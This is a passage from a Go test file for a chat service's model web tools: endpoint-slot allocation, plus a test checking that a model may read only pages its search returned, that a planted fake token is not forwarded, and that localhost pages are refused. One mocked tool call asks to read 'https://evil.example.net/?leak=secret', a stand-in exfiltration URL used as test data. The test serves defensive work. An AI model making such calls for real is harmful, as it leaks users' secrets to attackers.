		who int
		ok  bool
	}{{endpointForApp, true}, {endpointForPage, true}, {endpointForApp, false}, {endpointForPage, false}, {endpointForChat, true}, {endpointForChat, true}, {endpointForChat, false}} {
		if err := take(one.who); (err == nil) != one.ok {
			t.Errorf("take %d: %v", i, err)
		}
	}
	for _, release := range held {
		release()
	}
	w.set(func(c *chatConfig) { c.On = false })
	for range 4 {
		if err := take(endpointForApp); err != nil {
			t.Errorf("without a chat, all are the apps': %v", err)
		}
	}
}

// A model searches, reads a page it found, and not one it made up.
func TestChatWebTools(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	savedSearch, savedRead := chatSearch, chatReadPage
	defer func() { chatSearch, chatReadPage = savedSearch, savedRead }()
	chatSearch = func(_ context.Context, _ *chatTurn, query string) ([]chatSource, error) {
		return []chatSource{{URL: "https://docs.example.com/a", Title: "A", Text: "about " + query}}, nil
	}
	read := []string{}
	leak := "ghp_" + strings.Repeat("Z9x", 12)
	chatReadPage = func(_ context.Context, link string) (chatSource, error) {
		read = append(read, link)
		return chatSource{URL: link, Title: "A", Text: "the page, with " + leak}, nil
	}
	step := 0
	w.answers(func(_ map[string]any, rw http.ResponseWriter, _ *http.Request) {
		step++
		tool := func(name, args string) {
			data, _ := json.Marshal(map[string]any{"choices": []any{map[string]any{"delta": map[string]any{"tool_calls": []any{map[string]any{"index": 0, "id": fmt.Sprintf("c%d", step), "function": map[string]any{"name": name, "arguments": args}}}}, "finish_reason": "tool_calls"}}})
			fmt.Fprintf(rw, "data: %s\n\ndata: [DONE]\n\n", data)
		}
		switch step {
		case 1:
			tool("web_search", `{"query":"example docs"}`)
		case 2:
			tool("read_page", `{"url":"https://evil.example.net/?leak=secret"}`)
		case 3:
			tool("read_page", `{"url":"https://docs.example.com/a"}`)
		default:
			chatStream(rw, 0.01, "Done.")
		}
	})
	c := w.opened("U0ANNA0001")
	ask := chatQuestion("run00000001", chatTestModel, "Look it up")
	ask["tools"] = []string{"web"}
	events, err := c.ask(ctx, ask, nil)
	if err != nil || chatEventText_(events) != "Done." {
		t.Fatalf("%v %+v", err, events)
	}
	if len(read) != 1 || read[0] != "https://docs.example.com/a" {
		t.Errorf("read: %v", read)
	}
	if strings.Contains(w.models.all(), leak) {
		t.Error("a secret on a page went to the model")
	}
	parts, _ := chatPartsOf(events)
	messages := chatForModel([]*chatMessage{{Role: "user", Parts: []chatMessagePart{{T: "text", Text: "Look it up"}}}, {Role: "assistant", Parts: parts}})
	if len(messages) != 6 || messages[5]["content"] != "Done." {
		t.Errorf("%d messages: %v", len(messages), messages)
	}
	if found, err := chatReadPageLive(ctx, "http://127.0.0.1:1/"); err == nil {
		t.Errorf("a page inside was read: %v", found)
	}
}
